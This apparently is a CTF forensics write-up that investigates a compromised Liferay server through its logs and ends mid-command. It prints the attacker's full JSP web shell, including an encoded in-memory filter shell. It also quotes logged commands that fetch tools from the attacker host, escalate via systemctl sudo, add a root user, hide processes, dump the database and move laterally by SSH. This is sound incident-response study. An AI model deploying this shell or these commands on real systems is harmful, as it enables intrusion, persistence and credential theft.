---
title: "VCS PASSPORT 2026 – IGNITING YOUR TRUE PASSION!"
description: "CTF Blue"
publishDate: "2026-12-25"
tags: ["easy","ctf", "dfir"]
section: "posts"
draft: False
coverImage:
  src: "/images/vcs/paint.png"
  alt: "thumbnail"
---
# FOR3
Description: <br>
A server has been compromised. Investigate and answer every question.
<br>
Evidents: <br>
We are given a VMware virtual machine artifact,  `Ubuntu 64-bit`
```text
.
├── CTF
│   ├── Ubuntu 64-bit-0.scoreboard
│   ├── mksSandbox-0.log
│   ├── mksSandbox-1.log
│   ├── mksSandbox-2.log
│   └── mksSandbox.log
├── Ubuntu 64-bit-0.scoreboard
├── Ubuntu 64-bit-000002.vmdk
├── Ubuntu 64-bit-1.scoreboard
├── Ubuntu 64-bit-2.scoreboard
├── Ubuntu 64-bit-9a544387.vmem
├── Ubuntu 64-bit-9a544387.vmss
├── Ubuntu 64-bit-Snapshot2.vmem
├── Ubuntu 64-bit-Snapshot2.vmsn
├── Ubuntu 64-bit.nvram
├── Ubuntu 64-bit.scoreboard
├── Ubuntu 64-bit.vmdk
├── Ubuntu 64-bit.vmsd
├── Ubuntu 64-bit.vmx
├── Ubuntu 64-bit.vmx.lck
│   └── M20824.lck
├── Ubuntu 64-bit.vmxf
├── mksSandbox-0.log
├── mksSandbox-1.log
├── mksSandbox-2.log
├── mksSandbox.log
├── vmware-0.log
├── vmware-1.log
├── vmware-2.log
└── vmware.log
```

## PART A <br>

### [A1/8] The attacker obtained database credentials from a source exposed on the web server. What was that source?
Service : `liferay-ce-portal-7.2.0-ga1` <br>
Investigating access log `/opt/liferay/liferay-ce-portal-7.2.0-ga1/tomcat-9.0.17/logs/localhost_access_log.2026-12-18.log` show a lot of requests to sensitive file `/.env`, `/backup.sql`, `/WEB-INF/web.xml` but all return HTTP 404. 
```
203.0.113.42 - - [18/Dec/2026:11:52:37 +0000] "GET /robots.txt HTTP/1.1" 200 23 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:37 +0000] "GET /sitemap.xml HTTP/1.1" 200 495 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:38 +0000] "GET /.env HTTP/1.1" 404 42896 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:38 +0000] "GET /.env.bak HTTP/1.1" 404 42949 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:38 +0000] "GET /backup.zip HTTP/1.1" 404 42944 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:38 +0000] "GET /backup.sql HTTP/1.1" 404 42944 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:38 +0000] "GET /db.sql HTTP/1.1" 404 42912 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:38 +0000] "GET /dump.sql HTTP/1.1" 404 42928 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:38 +0000] "GET /admin/ HTTP/1.1" 404 42922 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:38 +0000] "GET /administrator/ HTTP/1.1" 404 42986 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:38 +0000] "GET /phpmyadmin/ HTTP/1.1" 404 42962 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:39 +0000] "GET /manager/html HTTP/1.1" 404 42970 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:39 +0000] "GET /.svn/entries HTTP/1.1" 404 42991 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:39 +0000] "GET /.svn/wc.db HTTP/1.1" 404 42996 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:39 +0000] "GET /.DS_Store HTTP/1.1" 404 42936 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:39 +0000] "GET /server-status HTTP/1.1" 404 42947 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:39 +0000] "GET /.htaccess HTTP/1.1" 404 42936 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:39 +0000] "GET /.htpasswd HTTP/1.1" 404 42936 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:39 +0000] "GET /web-inf/web.xml HTTP/1.1" 404 745 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:39 +0000] "GET /WEB-INF/web.xml HTTP/1.1" 404 745 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:39 +0000] "GET /.aws/credentials HTTP/1.1" 404 43023 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:39 +0000] "GET /composer.json HTTP/1.1" 404 42968 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:39 +0000] "GET /package.json HTTP/1.1" 404 42960 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:40 +0000] "GET /yarn.lock HTTP/1.1" 404 42936 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:40 +0000] "GET /.gitignore HTTP/1.1" 404 42944 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:40 +0000] "GET /wp-admin/ HTTP/1.1" 404 42946 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:40 +0000] "GET /jmx-console/ HTTP/1.1" 404 42970 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:40 +0000] "GET /solr/ HTTP/1.1" 404 42914 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:40 +0000] "GET /actuator HTTP/1.1" 404 42907 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:54 +0000] "GET /web/guest HTTP/1.1" 200 44626 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:54 +0000] "GET /c HTTP/1.1" 302 - "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:55 +0000] "GET /image/company_logo HTTP/1.1" 200 634 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
```
Then the Tomcat access log showed that the attacker used `python-requests/2.32.3` to access the exposed `.git` directory at `/html/.git/`
```
203.0.113.42 - - [18/Dec/2026:11:52:55 +0000] "GET /.git/HEAD HTTP/1.1" 404 42928 "-" "python-requests/2.32.3"
203.0.113.42 - - [18/Dec/2026:11:52:55 +0000] "GET /api/jsonws HTTP/1.1" 200 24606 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
203.0.113.42 - - [18/Dec/2026:11:52:55 +0000] "GET /.git/config HTTP/1.1" 404 42944 "-" "python-requests/2.32.3"
203.0.113.42 - - [18/Dec/2026:11:52:55 +0000] "GET /html/.git/HEAD HTTP/1.1" 200 23 "-" "python-requests/2.32.3"
203.0.113.42 - - [18/Dec/2026:11:52:55 +0000] "GET /html/.git/config HTTP/1.1" 200 92 "-" "python-requests/2.32.3"
203.0.113.42 - - [18/Dec/2026:11:52:55 +0000] "GET /html/.git/index HTTP/1.1" 404 663 "-" "python-requests/2.32.3"
203.0.113.42 - - [18/Dec/2026:11:52:55 +0000] "GET /html/.git/logs/HEAD HTTP/1.1" 404 663 "-" "python-requests/2.32.3"
203.0.113.42 - - [18/Dec/2026:11:55:45 +0000] "GET /html/.git/HEAD HTTP/1.1" 200 23 "-" "python-requests/2.32.3"
203.0.113.42 - - [18/Dec/2026:11:55:45 +0000] "GET /html/.git/config HTTP/1.1" 200 92 "-" "python-requests/2.32.3"
203.0.113.42 - - [18/Dec/2026:11:55:45 +0000] "GET /html/.git/description HTTP/1.1" 200 73 "-" "python-requests/2.32.3"
203.0.113.42 - - [18/Dec/2026:11:55:45 +0000] "GET /html/.git/info/exclude HTTP/1.1" 200 240 "-" "python-requests/2.32.3"
203.0.113.42 - - [18/Dec/2026:11:55:45 +0000] "GET /html/.git/logs/HEAD HTTP/1.1" 404 663 "-" "python-requests/2.32.3"
203.0.113.42 - - [18/Dec/2026:11:55:46 +0000] "GET /html/.git/logs/refs/heads/master HTTP/1.1" 404 663 "-" "python-requests/2.32.3"
203.0.113.42 - - [18/Dec/2026:11:55:46 +0000] "GET /html/.git/refs/heads/master HTTP/1.1" 404 663 "-" "python-requests/2.32.3"
203.0.113.42 - - [18/Dec/2026:11:55:46 +0000] "GET /html/.git/COMMIT_EDITMSG HTTP/1.1" 404 663 "-" "python-requests/2.32.3"
203.0.113.42 - - [18/Dec/2026:11:55:46 +0000] "GET /html/.git/index HTTP/1.1" 404 663 "-" "python-requests/2.32.3"
203.0.113.42 - - [18/Dec/2026:11:55:46 +0000] "GET /html/.git/ORIG_HEAD HTTP/1.1" 404 663 "-" "python-requests/2.32.3"
203.0.113.42 - - [18/Dec/2026:11:55:46 +0000] "GET /html/.git/.git/objects/info/packs HTTP/1.1" 404 663 "-" "python-requests/2.32.3"
```
Answer: `.git`

### [A2/8] Which tool did the attacker use to retrieve that source? (the User-Agent seen in the access log)
Answer: `python-requests/2.32.3`

### [A3/8] Through which vulnerability did the attacker achieve remote code execution?
After discovering the `.git` directory, the attacker sent a POST request to `/api/jsonws/invoke` and lots of `/html/common/sysinfo.jsp` requests. I then looked for CVE affecting `liferay` version `7.2.0`.
```
203.0.113.42 - - [18/Dec/2026:11:58:24 +0000] "POST /api/jsonws/invoke HTTP/1.1" 500 5018 "-" "curl/7.81.0"
203.0.113.42 - - [18/Dec/2026:11:58:35 +0000] "POST /html/common/sysinfo.jsp HTTP/1.1" 200 153 "-" "curl/7.81.0"
203.0.113.42 - - [18/Dec/2026:11:58:35 +0000] "POST /html/common/sysinfo.jsp HTTP/1.1" 200 55 "-" "curl/7.81.0"
203.0.113.42 - - [18/Dec/2026:11:59:39 +0000] "POST /html/common/sysinfo.jsp HTTP/1.1" 200 1 "-" "curl/7.81.0"
203.0.113.42 - - [18/Dec/2026:11:59:41 +0000] "POST /x.jsp HTTP/1.1" 200 6 "-" "curl/7.81.0"
```
![img](/public/images/vcs/demo.png)
*Img: demo from https://codewhitesec.blogspot.com/2020/03/liferay-portal-json-vulns.html* <br>
ref CVE: <br>1. https://blog.viettelcybersecurity.com/cac-lo-hong-bao-mat-duoc-khai-thac-nhieu-trong-6-thang-dau-nam-2023-phan-1/ <br> 2. https://codewhitesec.blogspot.com/2020/03/liferay-portal-json-vulns.html

Answer: `CVE-2020-7961`

I found `sysinfo.jsp` under `tomcat-9.0.17/webapps/ROOT/html/common/`. Its source code showed that it could execute commands and register an in-memory web shell.
```java title='sysinfo.jsp'
< % @ page
import = "java.io.*,java.util.*,java.lang.reflect.*,javax.servlet.*,javax.servlet.http.*,org.apache.catalina.core.*,org.apache.tomcat.util.descriptor.web.*" % > < %
String PW = "Xk9!pQz7";
if (!PW.equals(request.getParameter("p"))) {
    out.println("<html><head><title>System Information</title></head><body><h3>Portal node status</h3>");
    out.println("Java: " + System.getProperty("java.version") + "<br>OS: " + System.getProperty("os.name"));
    out.println("<br>Uptime(ms): " + java.lang.management.ManagementFactory.getRuntimeMXBean().getUptime() + "</body></html>");
    return;
}
String cmd = request.getParameter("cmd");
if (cmd != null) {
    Process pc = Runtime.getRuntime().exec(new String[] {
        "/bin/sh",
        "-c",
        cmd
    });
    pc.waitFor();
    InputStream in = pc.getInputStream();
    int ch;
    while ((ch = in.read()) != -1) out.print((char) ch);
    InputStream er = pc.getErrorStream();
    while ((ch = er.read()) != -1) out.print((char) ch);
}
String NAME = "liferay-character-encoding";
try {
    byte[] bc = Base64.getDecoder().decode("yv66vgAAADcAqgoAKwBCBwBDBwBECABFCwACAEYIAEcIAEgLAAIASQoACgBKBwBLCgBMAE0KAAoATgoATwBQCABRCgAKAFIHAFMIAFQIAFUKABAAVgoAEABXCgAQAFgKADoAWQcAWgoAFwBCCgA7AFsKABcAXAoAOgBdCwADAF4IAF8LAAMAYAgAYQgAYgsAAwBjCwADAGQKAEwAZQoAFwBmCgBnAGgKAGkAagcAawsAAwBsCwA5AG0HAG4HAG8HAHABAAY8aW5pdD4BAAMoKVYBAARDb2RlAQAPTGluZU51bWJlclRhYmxlAQAEaW5pdAEAHyhMamF2YXgvc2VydmxldC9GaWx0ZXJDb25maWc7KVYBAAdkZXN0cm95AQAIZG9GaWx0ZXIBAFsoTGphdmF4L3NlcnZsZXQvU2VydmxldFJlcXVlc3Q7TGphdmF4L3NlcnZsZXQvU2VydmxldFJlc3BvbnNlO0xqYXZheC9zZXJ2bGV0L0ZpbHRlckNoYWluOylWAQANU3RhY2tNYXBUYWJsZQcAcQcAcgcAcwcAdAcAdQcAdgEACkV4Y2VwdGlvbnMHAHcHAHgBAApTb3VyY2VGaWxlAQAOTWVtRmlsdGVyLmphdmEMAC0ALgEAJWphdmF4L3NlcnZsZXQvaHR0cC9IdHRwU2VydmxldFJlcXVlc3QBACZqYXZheC9zZXJ2bGV0L2h0dHAvSHR0cFNlcnZsZXRSZXNwb25zZQEAAXEMAHkAegEABTcuMi4wAQANWC1BcGktVmVyc2lvbgwAewB6DAB8AH0BABBqYXZhL2xhbmcvU3RyaW5nBwB+DAB/AIIMAIMAhAcAhQwAhgCHAQAFVVRGLTgMAC0AiAEAGGphdmEvbGFuZy9Qcm9jZXNzQnVpbGRlcgEABy9iaW4vc2gBAAItYwwALQCJDACKAIsMAIwAjQwAjgCPAQAdamF2YS9pby9CeXRlQXJyYXlPdXRwdXRTdHJlYW0MAJAAkQwAkgCTDACUAJUMAJYAlwEACnRleHQvcGxhaW4MAJgAmQEADUNhY2hlLUNvbnRyb2wBAAhuby1zdG9yZQwAmgCbDACcAJ0MAJ4AoAwAoQCiBwCjDACkAKUHAKYMAJIApwEAE2phdmEvbGFuZy9FeGNlcHRpb24MAKgAlwwANACpAQAJTWVtRmlsdGVyAQAQamF2YS9sYW5nL09iamVjdAEAFGphdmF4L3NlcnZsZXQvRmlsdGVyAQAcamF2YXgvc2VydmxldC9TZXJ2bGV0UmVxdWVzdAEAHWphdmF4L3NlcnZsZXQvU2VydmxldFJlc3BvbnNlAQAZamF2YXgvc2VydmxldC9GaWx0ZXJDaGFpbgEAEWphdmEvbGFuZy9Qcm9jZXNzAQATamF2YS9pby9JbnB1dFN0cmVhbQEAAltCAQATamF2YS9pby9JT0V4Y2VwdGlvbgEAHmphdmF4L3NlcnZsZXQvU2VydmxldEV4Y2VwdGlvbgEADGdldFBhcmFtZXRlcgEAJihMamF2YS9sYW5nL1N0cmluZzspTGphdmEvbGFuZy9TdHJpbmc7AQAJZ2V0SGVhZGVyAQAGZXF1YWxzAQAVKExqYXZhL2xhbmcvT2JqZWN0OylaAQAQamF2YS91dGlsL0Jhc2U2NAEACmdldERlY29kZXIBAAdEZWNvZGVyAQAMSW5uZXJDbGFzc2VzAQAcKClMamF2YS91dGlsL0Jhc2U2NCREZWNvZGVyOwEABHRyaW0BABQoKUxqYXZhL2xhbmcvU3RyaW5nOwEAGGphdmEvdXRpbC9CYXNlNjQkRGVjb2RlcgEABmRlY29kZQEAFihMamF2YS9sYW5nL1N0cmluZzspW0IBABcoW0JMamF2YS9sYW5nL1N0cmluZzspVgEAFihbTGphdmEvbGFuZy9TdHJpbmc7KVYBABNyZWRpcmVjdEVycm9yU3RyZWFtAQAdKFopTGphdmEvbGFuZy9Qcm9jZXNzQnVpbGRlcjsBAAVzdGFydAEAFSgpTGphdmEvbGFuZy9Qcm9jZXNzOwEADmdldElucHV0U3RyZWFtAQAXKClMamF2YS9pby9JbnB1dFN0cmVhbTsBAARyZWFkAQAFKFtCKUkBAAV3cml0ZQEAByhbQklJKVYBAAd3YWl0Rm9yAQADKClJAQAJc2V0U3RhdHVzAQAEKEkpVgEADnNldENvbnRlbnRUeXBlAQAVKExqYXZhL2xhbmcvU3RyaW5nOylWAQAJc2V0SGVhZGVyAQAnKExqYXZhL2xhbmcvU3RyaW5nO0xqYXZhL2xhbmcvU3RyaW5nOylWAQAPZ2V0T3V0cHV0U3RyZWFtAQAlKClMamF2YXgvc2VydmxldC9TZXJ2bGV0T3V0cHV0U3RyZWFtOwEACmdldEVuY29kZXIBAAdFbmNvZGVyAQAcKClMamF2YS91dGlsL0Jhc2U2NCRFbmNvZGVyOwEAC3RvQnl0ZUFycmF5AQAEKClbQgEAGGphdmEvdXRpbC9CYXNlNjQkRW5jb2RlcgEABmVuY29kZQEABihbQilbQgEAIWphdmF4L3NlcnZsZXQvU2VydmxldE91dHB1dFN0cmVhbQEABShbQilWAQAJc2VuZEVycm9yAQBAKExqYXZheC9zZXJ2bGV0L1NlcnZsZXRSZXF1ZXN0O0xqYXZheC9zZXJ2bGV0L1NlcnZsZXRSZXNwb25zZTspVgAhACoAKwABACwAAAAEAAEALQAuAAEALwAAAB0AAQABAAAABSq3AAGxAAAAAQAwAAAABgABAAAAAgABADEAMgABAC8AAAAZAAAAAgAAAAGxAAAAAQAwAAAABgABAAAAAwABADMALgABAC8AAAAZAAAAAQAAAAGxAAAAAQAwAAAABgABAAAAAwABADQANQACAC8AAAGRAAYADQAAAOkrwAACOgQswAADOgUZBBIEuQAFAgA6BhIGGQQSB7kACAIAtgAJmQC7GQbGALa7AApZuAALGQa2AAy2AA0SDrcADzoHuwAQWQa9AApZAxIRU1kEEhJTWQUZB1O3ABMEtgAUtgAVOggZCLYAFjoJuwAXWbcAGDoKESAAvAg6CxkJGQu2ABlZNgyeABAZChkLAxUMtgAap//pGQi2ABtXGQURAMi5ABwCABkFEh25AB4CABkFEh8SILkAIQMAGQW5ACIBALgAIxkKtgAktgAltgAmpwAPOgcZBREB9LkAKAIAsS0rLLkAKQMAsQABAC0A0ADTACcAAgAwAAAANgANAAAABQAMAAYAFwAHAC0ACQBDAAoAZgALAH0ADACdAA0AuwAOANAADwDfABAA4AASAOgAEwA2AAAAUgAF/wB9AAwHACoHADcHADgHADkHAAIHAAMHAAoHAAoHADoHADsHABcHADwAAPwAGQH/ADsABwcAKgcANwcAOAcAOQcAAgcAAwcACgABBwAnCwAAPQAAAAYAAgA+AD8AAgBAAAAAAgBBAIEAAAASAAIATwBMAIAACQBnAEwAnwAJ");
    ServletContext sc = request.getServletContext();
    Field f1 = sc.getClass().getDeclaredField("context");
    f1.setAccessible(true);
    ApplicationContext ac = (ApplicationContext) f1.get(sc);
    Field f2 = ApplicationContext.class.getDeclaredField("context");
    f2.setAccessible(true);
    StandardContext ctx = (StandardContext) f2.get(ac);
    Field fcf = StandardContext.class.getDeclaredField("filterConfigs");
    fcf.setAccessible(true);
    Map fcs = (Map) fcf.get(ctx);
    if (fcs.get(NAME) == null) {
        ClassLoader cl = new ClassLoader(Thread.currentThread().getContextClassLoader()) {
            public Class < ? > findClass(String n) throws ClassNotFoundException {
                return "MemFilter".equals(n) ? defineClass(n, bc, 0, bc.length) : super.findClass(n);
            }
        };
        Class < ? > c = cl.loadClass("MemFilter");
        FilterDef fd = new FilterDef();
        fd.setFilterName(NAME);
        fd.setFilterClass(c.getName());
        fd.setFilter((Filter) c.newInstance());
        ctx.addFilterDef(fd);
        FilterMap fm = new FilterMap();
        fm.setFilterName(NAME);
        fm.addURLPattern("/*");
        fm.setDispatcher("REQUEST");
        ctx.addFilterMapBefore(fm);
        Class < ? > afc = Class.forName("org.apache.catalina.core.ApplicationFilterConfig");
        Constructor < ? > k = afc.getDeclaredConstructor(org.apache.catalina.Context.class, FilterDef.class);
        k.setAccessible(true);
        fcs.put(NAME, k.newInstance(ctx, fd));
    }
} catch (Throwable t) {} %
>
```

### [A4/8] The attacker escalated from the application user to root via a misconfiguration. Give the exact rule.

Inspecting `/etc/sudoers.d/liferay-tomcat` file
```
liferay ALL=(root) NOPASSWD: /usr/bin/systemctl *
```
This configuration allow `liferay` account to run `systemctl` with arbitrary arguments as `root` without entering a password. <br>
Answer: `liferay ALL=(root) NOPASSWD: /usr/bin/systemctl *`

### [A5/8] Which (now deleted) oneshot systemd unit did the attacker use to run a payload as root? Only journald remembers it.
The system journal showed that systemd loaded and started `liferay-reindex.service`, a oneshot unit that ran `/tmp/.X11unix/kit/root_stage1.sh` as root.
```
Dec 18 12:01:11 web sudo[22222]:     root : PWD=/ ; USER=liferay ; COMMAND=/usr/bin/curl -s --interface 203.0.113.42 -A curl/7.81.0 --data-urlencode p=Xk9!pQz7 --data-urlencode 'cmd=whoami; sudo -n -l' http://127.0.0.1:8080/html/common/sysinfo.jsp
Dec 18 12:01:11 web sudo[22222]: pam_unix(sudo:session): session opened for user liferay(uid=999) by (uid=0)
Dec 18 12:01:11 web sudo[22222]: pam_unix(sudo:session): session closed for user liferay
Dec 18 12:01:11 web sudo[22230]:     root : PWD=/ ; USER=liferay ; COMMAND=/usr/bin/curl -s --interface 203.0.113.42 -A curl/7.81.0 --data-urlencode p=Xk9!pQz7 --data-urlencode 'cmd=mkdir -p /tmp/.X11unix && printf \'%s\\n\' \'[Unit]\' \'Description=Liferay search reindex\' \'After=liferay.service\' \'\' \'[Service]\' \'Type=oneshot\' \'ExecStart=/bin/bash /tmp/.X11unix/kit/root_stage1.sh\' > /tmp/.X11unix/liferay-reindex.service && sudo -n /usr/bin/systemctl link /tmp/.X11unix/liferay-reindex.service && sudo -n /usr/bin/systemctl start liferay-reindex.service' http://127.0.0.1:8080/html/common/sysinfo.jsp
Dec 18 12:01:11 web sudo[22230]: pam_unix(sudo:session): session opened for user liferay(uid=999) by (uid=0)
Dec 18 12:01:11 web sudo[22234]:  liferay : PWD=/ ; USER=root ; COMMAND=/usr/bin/systemctl link /tmp/.X11unix/liferay-reindex.service
Dec 18 12:01:11 web sudo[22234]: pam_unix(sudo:session): session opened for user root(uid=0) by (uid=999)
Dec 18 12:01:11 web systemd[1]: Reloading.
Dec 18 12:01:11 web systemd[1]: Configuration file /run/systemd/system/netplan-ovs-cleanup.service is marked world-inaccessible. This has no effect as configuration data is accessible via APIs without restrictions. Proceeding anyway.
Dec 18 12:01:12 web systemd[1]: /lib/systemd/system/snapd.service:23: Unknown key name 'RestartMode' in section 'Service', ignoring.
Dec 18 12:01:12 web sudo[22234]: pam_unix(sudo:session): session closed for user root
Dec 18 12:01:12 web sudo[22274]:  liferay : PWD=/ ; USER=root ; COMMAND=/usr/bin/systemctl start liferay-reindex.service
Dec 18 12:01:12 web sudo[22274]: pam_unix(sudo:session): session opened for user root(uid=0) by (uid=999)
Dec 18 12:01:12 web systemd[1]: Configuration file /etc/systemd/system/liferay-reindex.service is marked world-inaccessible. This has no effect as configuration data is accessible via APIs without restrictions. Proceeding anyway.
Dec 18 12:01:12 web systemd[1]: Starting Liferay search reindex...
Dec 18 12:01:13 web useradd[22282]: new group: name=svc-monitor, GID=1001
Dec 18 12:01:13 web useradd[22282]: new user: name=svc-monitor, UID=0, GID=1001, home=/var/lib/monitor, shell=/bin/bash, from=none
Dec 18 12:01:14 web systemd[1]: Reloading.
```
Answer: `liferay-reindex.service`

### [A6/8] Which brute-force tool did the attacker download (not installed via apt), and in which file did it log results?

The system journal showed that the attacker used curl to download `hydra`.
```
Dec 18 11:59:54 web sudo[21993]:     root : PWD=/ ; USER=liferay ; COMMAND=/usr/bin/curl -s --interface 203.0.113.42 -A curl/7.81.0 --data-urlencode p=Xk9!pQz7 --data-urlencode 'cmd=cd /tmp/.X11unix/kit && curl -sO http://203.0.113.42:8081/tools/hydra && for l in $(curl -s http://203.0.113.42:8081/tools/libs.txt); do curl -sO http://203.0.113.42:8081/tools/$l; done && chmod +x hydra && ls -la' http://127.0.0.1:8080/html/common/sysinfo.jsp
```
I found the results in `/var/lib/.systemd/hydra.log`.
```
# Hydra v9.2 run at 2026-12-18 12:06:02 on kit/targets.txt ssh (/var/lib/.systemd/kit/hydra -L kit/users.txt -P kit/pass.txt -M kit/targets.txt -t 4 -w 5 -f -V -o /var/lib/.systemd/hydra.log ssh)
[22][ssh] host: 10.10.8.21   login: oracle   password: Welcome#2020!
```
Answer: `hydra | hydra.log`
### [A7/8] The attacker brute-forced internal hosts over SSH and succeeded on exactly one. Give IP, port, user and password.
Based on `hydra.log`<br>
Answer: `10.10.8.21:22:oracle:Welcome#2020!`

### [A8/8] Which database table did the attacker dump, and where was the dump stored?
The command history of root shows that the attacker used `mysqldump` to export the `User_` and `Contact_` tables from the lportal database to `/var/lib/.systemd/dump.sql`.
A8 accepted `User_ | /var/lib/.systemd/dump.sql`, but the command confirms that the dump included both tables.
```shell
export PS1='ATK$ '
cd /var/lib/.systemd
mysql -u liferay -p'L1f3ray#DB2020!' lportal
mysqldump -u liferay -p'L1f3ray#DB2020!' lportal User_ Contact_ > /var/lib/.systemd/dump.sql
install -m 644 kit/db-backup.service /etc/systemd/system/db-backup.service
systemctl daemon-reload && systemctl enable --now db-backup.service
echo /usr/local/lib/libprocesshider.so > /etc/ld.so.preload
LD_LIBRARY_PATH=/var/lib/.systemd/kit /var/lib/.systemd/kit/hydra -L kit/users.txt -P kit/pass.txt -M kit/targets.txt ssh -t 4 -w 5 -f -V -o /var/lib/.systemd/hydra.log 2>&1 | tee /var/lib/.systemd/hydra.verbose.log
sshpass -p 'Welcome#2020!' ssh -o StrictHostKeyChecking=accept-new -b 203.0.113.42 oracle@10.10.8.21 'id; hostname; uname -a' > kit/loot/10.10.8.21.txt 2>&1
exit
```
Answer: `User_ | /var/lib/.systemd/dump.sql`

## PART B<br>
The attacker left 7 items on the server. Below is what each
one DOES - not what it is. Investigate the VM, identify each technique,
then submit its MITRE ATT&CK technique ID in ANY order, one at a time. <br>
### [B1] The attacker left web shell components inside the web application: one as a file on disk with an altered timestamp, and one that runs only inside the web server process with no file on disk.
`Web Shell T1505.003`
#### (1/2) Web shell (file on disk): where is it (relative to the web root) and what date was its mtime faked to?
![img](/public/images/vcs/time.png)
Answer: `html/common/sysinfo.jsp | 31-05-2019`
#### (2/2) Memory shell (in-process only): what name is it registered under, and which header:value plus parameter activate it?

The system journal showed that at 11:59:39 UTC, the attacker used `sysinfo.jsp` to write a second payload `x.jsp`, to the Tomcat web root
```
Dec 18 11:59:39 web sudo[21972]:     root : PWD=/ ; USER=liferay ; COMMAND=/usr/bin/curl -s --interface 203.0.113.42 -A curl/7.81.0 --data-urlencode p=Xk9!pQz7 --data-urlencode 'cmd=printf %s
